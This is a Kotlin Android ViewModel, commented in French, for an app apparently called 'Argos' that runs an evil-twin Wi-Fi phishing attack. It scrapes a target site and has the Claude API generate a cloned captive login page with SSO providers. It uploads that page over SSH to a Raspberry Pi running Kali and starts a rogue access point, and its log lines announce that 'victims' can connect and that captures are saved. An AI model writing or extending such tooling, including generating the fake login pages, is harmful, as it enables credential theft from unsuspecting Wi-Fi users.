package com.example.argos.viewmodel

import android.content.Context
import androidx.lifecycle.ViewModel
import androidx.lifecycle.viewModelScope
import com.example.argos.api.ClaudeService
import com.example.argos.service.WebScraperService
import com.example.argos.ssh.SSHService
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.flow.StateFlow
import kotlinx.coroutines.flow.asStateFlow
import kotlinx.coroutines.launch
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class AIGenerationViewModel(private val context: Context) : ViewModel() {
    private val sshService = SSHService(context)
    private val webScraperService = WebScraperService(context)
    private val claudeService = ClaudeService(context)
    
    private val _isGenerating = MutableStateFlow(false)
    val isGenerating: StateFlow<Boolean> = _isGenerating.asStateFlow()
    
    private val _generatedHtml = MutableStateFlow<String?>(null)
    val generatedHtml: StateFlow<String?> = _generatedHtml.asStateFlow()
    
    private val _generationError = MutableStateFlow<String?>(null)
    val generationError: StateFlow<String?> = _generationError.asStateFlow()
    
    private val _generatedFilePath = MutableStateFlow<String?>(null)
    val generatedFilePath: StateFlow<String?> = _generatedFilePath.asStateFlow()
    
    private val _generationLogs = MutableStateFlow<List<String>>(emptyList())
    val generationLogs: StateFlow<List<String>> = _generationLogs.asStateFlow()
    
    private fun addLog(message: String) {
        val currentLogs = _generationLogs.value.toMutableList()
        currentLogs.add(message)
        _generationLogs.value = currentLogs
    }
    
    /**
     * Vérifie si le réseau actuel a accès à Internet
     */
    private fun hasInternetAccess(): Boolean {
        val connectivityManager = context.getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
        val activeNetwork = connectivityManager.activeNetwork ?: return false
        val capabilities = connectivityManager.getNetworkCapabilities(activeNetwork) ?: return false
        
        // Vérifier si le réseau a la capacité INTERNET et est validé
        return capabilities.hasCapability(android.net.NetworkCapabilities.NET_CAPABILITY_INTERNET) &&
               capabilities.hasCapability(android.net.NetworkCapabilities.NET_CAPABILITY_VALIDATED)
    }
    
    /**
     * Génère une page captive directement sur le téléphone (via 5G/WiFi) puis l'envoie au Pi
     */
    fun generatePage(targetUrl: String, ssoProviders: List<String>, additionalComments: String = "") {
        viewModelScope.launch {
            try {
                _isGenerating.value = true
                _generationError.value = null
                _generatedHtml.value = null
                _generationLogs.value = emptyList()
                
                android.util.Log.d("AIGenerationVM", "▶ Génération locale: $targetUrl")
                addLog("🚀 Démarrage de la génération locale (Android)")
                
                // Vérifier l'accès Internet
                if (!hasInternetAccess()) {
                    android.util.Log.w("AIGenerationVM", "⚠️ Pas d'accès Internet détecté")
                    addLog("⚠️ Le WiFi actuel (Argos-Direct) n'a pas d'accès Internet")
                    addLog("💡 Veuillez désactiver temporairement le WiFi pour utiliser la 4G")
                    _generationError.value = "Pas d'accès Internet. Désactivez le WiFi pour utiliser la 4G."
                    return@launch
                }
                
                addLog("✓ Connexion Internet détectée")
                
                // 1. Scraper le site cible (depuis le téléphone)
                addLog("🔍 Scraping de $targetUrl...")
                val scrapeResult = webScraperService.scrapeContent(targetUrl)
                
                if (scrapeResult.isFailure) {
                    throw Exception("Erreur scraping: ${scrapeResult.exceptionOrNull()?.message}")
                }
                
                val htmlContent = scrapeResult.getOrNull() ?: ""
                addLog("✓ Site scrapé (${htmlContent.length} caractères)")
                
                // 2. Appeler l'API Claude (depuis le téléphone)
                addLog("🧠 Envoi à Claude AI...")
                val aiResult = claudeService.generateHtml(targetUrl, htmlContent, ssoProviders)
                
                if (aiResult.isFailure) {
                    throw Exception("Erreur IA: ${aiResult.exceptionOrNull()?.message}")
                }
                
                val generatedHtml = aiResult.getOrNull() ?: ""
                _generatedHtml.value = generatedHtml
                addLog("✓ HTML généré par l'IA (${generatedHtml.length} caractères)")
                
                // 3. Sauvegarder localement sur le téléphone
                val timestamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
                val domain = targetUrl.replace(Regex("https?://(www\\.)?"), "").split("/")[0]
                val fileName = "captive_${domain}_$timestamp.html"
                
                // Créer le dossier templates si nécessaire
                val templatesDir = java.io.File(context.filesDir, "templates")
                if (!templatesDir.exists()) {
                    templatesDir.mkdirs()
                }
                
                // Sauvegarder le fichier
                val localFile = java.io.File(templatesDir, fileName)
                localFile.writeText(generatedHtml)
                addLog("✓ Fichier sauvegardé localement: $fileName")
                
                // 4. Tenter l'upload vers le Pi (si connecté au WiFi)
                if (hasInternetAccess()) {
                    addLog("⚠️ Toujours connecté à Internet, déconnectez-vous du WiFi d'abord")
                    addLog("💡 Une fois déconnecté, le fichier sera uploadé automatiquement")
                    _generatedFilePath.value = fileName
                } else {
                    addLog("📤 Tentative d'upload vers le Raspberry Pi...")
                    val uploadResult = sshService.uploadFile(fileName, generatedHtml)
                    
                    if (uploadResult.isSuccess) {
                        _generatedFilePath.value = fileName
                        addLog("✓ Fichier uploadé sur le Pi!")
                    } else {
                        // L'upload échouera si pas connecté au WiFi, c'est normal
                        _generatedFilePath.value = fileName
                        addLog("💾 Fichier prêt. Reconnectez-vous au WiFi Argos-Direct puis cliquez sur 'Uploader'")
                    }
                }
                
            } catch (e: Exception) {
                android.util.Log.e("AIGenerationVM", "Erreur: ${e.message}")
                _generationError.value = "Erreur: ${e.message}"
                addLog("❌ ${e.message}")
            } finally {
                _isGenerating.value = false
            }
        }
    }
    
    /**
     * Déploie l'Evil Twin avec le template généré
     */
    fun deployEvilTwin(ssid: String, channel: Int = 6) {
        viewModelScope.launch {
            try {
                val templatePath = _generatedFilePath.value
                if (templatePath == null) {
                    addLog("❌ Aucun template généré à déployer")
                    _generationError.value = "Veuillez d'abord générer un template"
                    return@launch
                }
                
                addLog("🚀 Démarrage de l'Evil Twin...")
                addLog("📡 SSID: $ssid")
                addLog("📡 Canal: $channel")
                addLog("📄 Template: $templatePath")
                
                // Arrêter l'Evil Twin existant si nécessaire
                addLog("🛑 Arrêt de l'Evil Twin existant...")
                sshService.stopEvilTwin()
                
                // Démarrer le nouvel Evil Twin
                addLog("▶️ Démarrage du nouvel Evil Twin...")
                val result = sshService.startEvilTwin(ssid, channel, templatePath)
                
                if (result.isSuccess) {
                    addLog("✅ Evil Twin '$ssid' actif!")
                    addLog("📱 Les victimes peuvent maintenant se connecter")
                    addLog("💾 Les captures seront dans /home/kali/argos/captures/")
                } else {
                    throw Exception("Erreur démarrage Evil Twin: ${result.exceptionOrNull()?.message}")
                }
                
            } catch (e: Exception) {
                android.util.Log.e("AIGenerationVM", "Erreur Evil Twin: ${e.message}")
                _generationError.value = "Erreur Evil Twin: ${e.message}"
                addLog("❌ ${e.message}")
            }
        }
    }
    
    /**
     * Arrête l'Evil Twin
     */
    fun stopEvilTwin() {
        viewModelScope.launch {
            try {
                addLog("🛑 Arrêt de l'Evil Twin...")
                val result = sshService.stopEvilTwin()
                
                if (result.isSuccess) {
                    addLog("✅ Evil Twin arrêté")
                } else {
                    addLog("⚠️ Erreur: ${result.exceptionOrNull()?.message}")
                }
            } catch (e: Exception) {
                addLog("❌ Erreur: ${e.message}")
            }
        }
    }
    
    /**
     * Upload manuel du template vers le Pi (après reconnexion WiFi)
     */
    fun uploadTemplate() {
        viewModelScope.launch {
            try {
                val fileName = _generatedFilePath.value
                if (fileName == null) {
                    addLog("❌ Aucun fichier à uploader")
                    return@launch
                }
                
                // Lire le fichier local
                val templatesDir = java.io.File(context.filesDir, "templates")
                val localFile = java.io.File(templatesDir, fileName)
                
                if (!localFile.exists()) {
                    addLog("❌ Fichier local introuvable: $fileName")
                    return@launch
                }
                
                val htmlContent = localFile.readText()
                
                addLog("📤 Upload vers le Raspberry Pi...")
                val uploadResult = sshService.uploadFile(fileName, htmlContent)
                
                if (uploadResult.isSuccess) {
                    addLog("✅ Fichier uploadé sur le Pi!")
                    addLog("🎯 Vous pouvez maintenant créer l'Evil Twin")
                } else {
                    addLog("❌ Erreur upload: ${uploadResult.exceptionOrNull()?.message}")
                    addLog("💡 Vérifiez que vous êtes connecté au WiFi Argos-Direct")
                }
                
            } catch (e: Exception) {
                addLog("❌ Erreur: ${e.message}")
            }
        }
    }
    
    /**
     * Réinitialise l'état de génération
     */
    fun clearGeneration() {
        _generatedHtml.value = null
        _generationError.value = null
        _generatedFilePath.value = null
        _generationLogs.value = emptyList()
        _isGenerating.value = false
    }
}

